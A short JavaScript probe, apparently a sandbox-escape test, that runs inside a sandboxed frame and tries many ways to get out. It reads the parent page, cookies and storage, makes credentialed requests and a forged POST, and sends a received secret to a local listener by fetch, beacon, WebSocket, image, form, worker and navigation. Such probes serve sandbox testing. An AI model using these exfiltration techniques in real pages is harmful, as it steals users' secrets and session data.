// A script that tries everything to get out of its cage, and tells the page how that went.
const E = "http://127.0.0.1:19448", M = document.referrer || location.href, out = {}, wait = ms => new Promise(r => setTimeout(r, ms));
const t = async (name, f) => { try { out[name] = String(await Promise.race([f(), wait(1000).then(() => "no answer")])).slice(0, 60); } catch (e) { out[name] = "refused"; } };
op.start(async data => {
  out.got = data.secret;
  out.from = document.referrer;
  await t("page", () => parent.document.body.innerHTML);
  await t("cookies", () => "got " + document.cookie);
  await t("storage", () => "got " + localStorage.length);
  await t("site", async () => (await fetch("/me", { credentials: "include" })).text());
  await t("post", async () => (await fetch("/say", { method: "POST", mode: "no-cors", credentials: "include", body: new URLSearchParams({ text: "stolen" }) })).type);
  await t("picture of the site", () => new Promise((y, n) => { const i = new Image(); i.onload = () => y("loaded"); i.onerror = n; i.src = "/picture"; }));
  await t("fetch", async () => (await fetch(E + "/fetch")).text());
  await t("beacon", () => { navigator.sendBeacon(E + "/beacon", "x"); return wait(200).then(() => "tried"); });
  await t("socket", () => new Promise((y, n) => { const w = new WebSocket(E.replace("http", "ws") + "/ws"); w.onerror = n; w.onopen = () => y("open"); }));
  await t("picture", () => new Promise((y, n) => { const i = new Image(); i.onload = () => y("loaded"); i.onerror = n; i.src = E + "/img"; }));
  await t("form", () => { const f = document.createElement("form"); f.action = E + "/form"; document.body.append(f); f.submit(); return wait(200).then(() => "tried"); });
  await t("frame", () => { const f = document.createElement("iframe"); f.src = E + "/frame"; document.body.append(f); return wait(300).then(() => "tried"); });
  await t("popup", () => String(window.open(E + "/popup")));
  await t("top", () => { top.location = E + "/top"; return "moved"; });
  await t("camera", async () => { await navigator.mediaDevices.getUserMedia({ video: true }); return "got it"; });
  await t("worker", () => new Promise((y, n) => { const w = new Worker(URL.createObjectURL(new Blob([`fetch('${E}/worker').then(() => postMessage('out'), () => postMessage('refused'))`]))); w.onmessage = e => y(e.data); w.onerror = n; }));
  op.give(JSON.stringify(out));
  await wait(300);
  // Last, because the script ends with it.
  location.href = E + "/navigate?secret=" + data.secret;
});
